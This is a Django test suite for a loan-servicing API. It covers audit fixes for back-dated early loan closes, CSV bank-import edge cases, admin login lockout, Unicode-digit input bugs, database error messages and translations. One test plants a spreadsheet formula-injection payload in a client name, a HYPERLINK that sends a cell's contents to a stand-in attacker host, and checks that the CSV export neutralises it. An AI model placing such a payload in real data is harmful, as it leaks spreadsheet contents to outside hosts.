"""Defects of the audit of the API, each with the test that fails without the fix."""
from datetime import timedelta
from decimal import Decimal
from unittest import mock

from django.conf import settings
from django.core.files.uploadedfile import SimpleUploadedFile
from django.db import DatabaseError, DataError, connection, transaction
from django.test import Client as HttpClient
from django.utils import timezone, translation
from django.utils.translation import gettext
from rest_framework.test import APIRequestFactory

from loans import bank_import, services
from loans.api.errors import api_exception_handler
from loans.api.login_counters import MAX_WRONG_LOGINS
from loans.models import Loan, LoanDecision, Payment, UnmatchedPayment

from .api_base import ApiBase
from .helpers import PASSWORD, ago


def csv_file(body):
    return SimpleUploadedFile("bank.csv", ("bank_ref,loan_id,amount_kzt,paid_at\n" + body).encode("utf-8"), content_type="text/csv")


class EarlyCloseDateTests(ApiBase):
    """A back-dated close made the payoff cheaper: the overdue installments were "not due yet" on that old day."""

    def test_the_payoff_of_an_old_date_is_cheaper_which_is_why_the_date_is_limited(self):
        today = timezone.localdate()
        cheap = services.payoff_quote(self.loan_a, self.loan_a.disbursed_at)["total_kzt"]
        honest = services.payoff_quote(self.loan_a, today)["total_kzt"]
        self.assertLess(cheap, honest)

    def test_a_date_before_the_disbursement_or_far_back_is_refused(self):
        officer = self.s["officer1"]
        cheap = services.payoff_quote(self.loan_a, self.loan_a.disbursed_at)["total_kzt"]
        with self.assertRaises(services.ServiceError):
            services.close_early(self.loan_a.pk, officer, cheap, self.loan_a.disbursed_at, "OLD-1")
        far = timezone.localdate() - timedelta(days=services.EARLY_CLOSE_BACKDATE_DAYS + 1)
        with self.assertRaises(services.ServiceError):
            services.close_early(self.loan_a.pk, officer, services.payoff_quote(self.loan_a, far)["total_kzt"], far, "OLD-2")
        self.loan_a.refresh_from_db()
        self.assertEqual(self.loan_a.status, Loan.Status.DISBURSED)
        self.assertFalse(Payment.objects.filter(bank_ref__in=["OLD-1", "OLD-2"]).exists())

    def test_the_same_through_the_api_gives_a_clear_error(self):
        cheap = services.payoff_quote(self.loan_a, self.loan_a.disbursed_at)["total_kzt"]
        body = {"amount_kzt": str(cheap), "bank_ref": "OLD-3", "paid_at": self.loan_a.disbursed_at.isoformat()}
        r = self.as_user("officer1").post(f"/api/loans/{self.loan_a.pk}/close-early/", body, format="json")
        self.assert_error(r, 400, "rule_broken")

    def test_a_date_of_a_few_days_ago_is_still_accepted_and_the_earliest_date_follows_the_last_payment(self):
        recent = timezone.localdate() - timedelta(days=services.EARLY_CLOSE_BACKDATE_DAYS)
        self.assertEqual(services.earliest_close_date(self.loan_a, timezone.localdate()), max(recent, self.loan_a.disbursed_at))
        services.post_payment(self.loan_a.pk, 1000, ago(1), "LAST-PAY")
        self.assertEqual(services.earliest_close_date(self.loan_a, timezone.localdate()), ago(1))


class ImportRowTests(ApiBase):
    """One bad row must not stop the file, and nothing may end in a 500."""

    def run_import(self, body):
        return bank_import.import_payments_csv(csv_file(body), self.s["collector"].user)

    def test_a_huge_amount_is_an_invalid_row_not_an_error(self):
        for amount in ("1e30", "1E+99999", "1e400", "99999999999999999999", "1000000000000"):
            with self.assertRaises(ValueError, msg=amount):
                bank_import.parse_amount(amount)
        res = self.run_import(f"H-1,{self.loan_a.pk},1e30,{ago(1)}\nH-2,{self.loan_a.pk},1000,{ago(1)}\n")
        self.assertEqual((res.unmatched, res.posted), (1, 1))  # the bad row is listed, the good row is posted
        self.assertEqual(UnmatchedPayment.objects.get(bank_ref="H-1").reason, "Amount is too large")

    def test_a_too_long_reference_is_invalid_and_the_others_go_on(self):
        res = self.run_import(f"{'X' * 61},{self.loan_a.pk},1000,{ago(1)}\nOK-1,{self.loan_a.pk},1000,{ago(1)}\n")
        self.assertEqual((res.invalid, res.posted), (1, 1))

    def test_a_file_with_a_nul_byte_is_refused_as_not_text(self):
        data = SimpleUploadedFile("bank.csv", b"bank_ref,loan_id,amount_kzt,paid_at\nA\x00B,1,1000,2026-01-01\n")
        with self.assertRaises(services.ServiceError):
            bank_import.import_payments_csv(data, self.s["collector"].user)

    def test_a_huge_loan_number_is_not_found_not_an_error(self):
        res = self.run_import(f"L-1,{'9' * 30},1000,{ago(1)}\nL-2,²,1000,{ago(1)}\n")
        self.assertEqual(res.unmatched, 2)

    def test_the_same_reference_from_a_parallel_import_is_a_duplicate_not_an_error(self):
        services.post_payment(self.loan_a.pk, 1000, ago(2), "RACE-1")
        # The other import saved RACE-1 after our check: the first check says "unknown", the insert hits the UNIQUE key.
        real, asked = bank_import.already_known, []

        def late_check(ref):
            if ref == "RACE-1" and not asked:
                asked.append(ref)
                return False
            return real(ref)

        with mock.patch.object(bank_import, "already_known", side_effect=late_check):
            res = self.run_import(f"RACE-1,{self.loan_a.pk},1000,{ago(1)}\nRACE-2,{self.loan_a.pk},1000,{ago(1)}\n")
        self.assertEqual(res.duplicates, 1)
        self.assertEqual(Payment.objects.filter(bank_ref="RACE-1").count(), 1)

    def test_the_row_limit_is_small_enough_for_the_web_server(self):
        self.assertLessEqual(settings.MAX_IMPORT_ROWS, 500)
        with self.settings(MAX_IMPORT_ROWS=2):
            with self.assertRaises(services.ServiceError) as caught:
                self.run_import("".join(f"R-{i},{self.loan_a.pk},10,{ago(1)}\n" for i in range(3)))
        self.assertIn("2", str(caught.exception))
        self.assertFalse(Payment.objects.filter(bank_ref__startswith="R-").exists())  # all or nothing


class AdminLoginLimitTests(ApiBase):
    def post(self, username, password):
        return self.admin_client.post("/admin/login/", {"username": username, "password": password, "next": "/admin/"})

    def setUp(self):
        super().setUp()
        self.admin_client = HttpClient()
        user = self.s["admin"].user
        user.is_staff = user.is_superuser = True
        user.save()
        self.username = user.username

    def test_a_good_password_logs_in(self):
        self.assertEqual(self.post(self.username, PASSWORD).status_code, 302)

    def test_wrong_passwords_block_the_admin_login_like_the_api_login(self):
        for _ in range(MAX_WRONG_LOGINS - 1):
            self.assertEqual(self.post(self.username, "wrong").status_code, 200)
        self.assertEqual(self.post(self.username, "wrong").status_code, 429)  # the 5th wrong one, as in the API login
        self.assertEqual(self.post(self.username, PASSWORD).status_code, 429)  # the right one too, while blocked

    def test_the_counter_is_shared_with_the_api_login(self):
        for _ in range(MAX_WRONG_LOGINS):
            self.as_user().post("/api/auth/login/", {"username": self.username, "password": "wrong"}, format="json")
        self.assertEqual(self.post(self.username, PASSWORD).status_code, 429)


class PlainDigitViewTests(ApiBase):
    """str.isdigit() is true for "²", and int("²") is an error: these inputs were a 500."""

    def test_odd_digits_in_a_query_are_text_not_an_error(self):
        for url in ("/api/loans/?q=²", "/api/payments/?q=²", "/api/search/?q=²", "/api/collections/?min_days=²",
                    f"/api/loans/?q={'9' * 30}", "/api/loans/?q=٣"):
            self.assertEqual(self.as_user("officer1").get(url).status_code, 200, url)
        self.assertEqual(self.as_user("collector").get("/api/collections/?min_days=²").status_code, 200)

    def test_odd_digits_in_the_trust_extra_are_a_validation_error(self):
        r = self.as_user("anna").get("/api/my/trust/?extra=²")
        self.assert_error(r, 400, "validation_error")


class CsvFormulaTests(ApiBase):
    def test_a_name_that_starts_like_a_formula_is_defused_in_the_export(self):
        late_loan = self.as_user("collector").get("/api/collections/").json()["results"][0]["loan_id"]
        late = Loan.objects.get(pk=late_loan).client
        late.full_name = '=HYPERLINK("http://evil.example/?x="&A1,"click")'
        late.save()
        r = self.as_user("collector").get("/api/collections/export.csv")
        text = r.content.decode("utf-8")
        self.assertNotIn('\n=HYPERLINK', text)
        self.assertIn("'=HYPERLINK", text)


class ClientInputTests(ApiBase):
    """The same person must not be entered twice with look-alike digits."""

    def create(self, **extra):
        body = {"iin": "990101300999", "full_name": "New Person", "phone": "+77010000999", "city": "Almaty",
                "monthly_income_kzt": "400000", **extra}
        return self.as_user("officer1").post("/api/clients/", body, format="json")

    def test_a_good_client_is_created(self):
        self.assertEqual(self.create().status_code, 201)

    def test_iin_and_phone_accept_only_the_digits_0_to_9(self):
        for iin in ("٩٩٠١٠١٣٠٠٩٩٩", "９９０１０１３００９９９", "99010130099x", "99010130099"):
            body = self.assert_error(self.create(iin=iin), 400, "validation_error")
            self.assertIn("iin", body["fields"], iin)
        body = self.assert_error(self.create(phone="+٧٧٠١١٢٣٤٥٦٧"), 400, "validation_error")
        self.assertIn("phone", body["fields"])

    def test_a_login_name_with_a_line_break_or_a_space_is_refused(self):
        admin = self.as_user("admin")
        for name in ("a b", "a\nb", "<x>"):
            r = admin.post("/api/users/", {"username": name, "full_name": "X", "role": "loan_officer", "password": PASSWORD}, format="json")
            self.assertEqual(r.status_code, 400, name)


class DatabaseErrorTextTests(ApiBase):
    def test_a_plain_database_error_gets_a_plain_sentence(self):
        error = DataError("value too long for type character varying(60)")
        response = api_exception_handler(error, {"request": APIRequestFactory().get("/")})
        self.assertEqual(response.status_code, 400)
        self.assertEqual(response.data["code"], "database")
        self.assertNotIn("character varying", response.data["detail"])

    def test_the_text_of_our_own_database_rule_is_still_shown(self):
        decision = LoanDecision.objects.first()
        self.assertIsNotNone(decision)
        with self.assertRaises(DatabaseError) as caught, transaction.atomic():
            with connection.cursor() as cursor:
                cursor.execute("DELETE FROM loan_decisions WHERE decision_id = %s", [decision.pk])
        response = api_exception_handler(caught.exception, {"request": APIRequestFactory().get("/")})
        self.assertEqual(response.data["code"], "database")
        self.assertTrue(response.data["detail"])


class TranslationTests(ApiBase):
    def test_the_new_messages_are_translated(self):
        for text in ("Amount is too large", "Too many rows (limit %(limit)s).", "The payment date cannot be before %(date)s.",
                     "The database refused this value. Please check the form."):
            for lang in ("ru", "kk"):
                with translation.override(lang):
                    self.assertNotEqual(gettext(text), text, f"{lang}: {text}")
        with translation.override("ru"):
            self.assertIn("2026-01-01", gettext("The payment date cannot be before %(date)s.") % {"date": "2026-01-01"})


class ReasonLanguageTests(ApiBase):
    """A saved import reason is shown in the language of the reader (the status part too)."""

    def test_a_not_active_reason_is_translated_in_ru(self):
        services.post_payment(self.loan_b.pk, services.remaining_debt(self.loan_b), ago(0), "RL-FULL")  # paid in full
        closed = Loan.objects.get(pk=self.loan_b.pk)
        data = SimpleUploadedFile("b.csv", f"bank_ref,loan_id,amount_kzt,paid_at\nRL-1,{closed.pk},1000,{ago(1)}\n".encode())
        bank_import.import_payments_csv(data, self.s["collector"].user)
        r = self.as_user("collector", lang="ru").get("/api/payments/unmatched/")
        reason = r.json()["results"][0]["reason"]
        self.assertIn("Закрыт", reason)
        self.assertNotIn("Closed", reason)

    def test_total_paid_counts_the_money_really_paid(self):
        r = self.as_user("officer1").get(f"/api/loans/{self.loan_a.pk}/").json()
        before = Decimal(r["balance"]["total_paid"])
        services.post_payment(self.loan_a.pk, 1000, ago(1), "TP-1")
        after = Decimal(self.as_user("officer1").get(f"/api/loans/{self.loan_a.pk}/").json()["balance"]["total_paid"])
        self.assertEqual(after - before, Decimal("1000"))
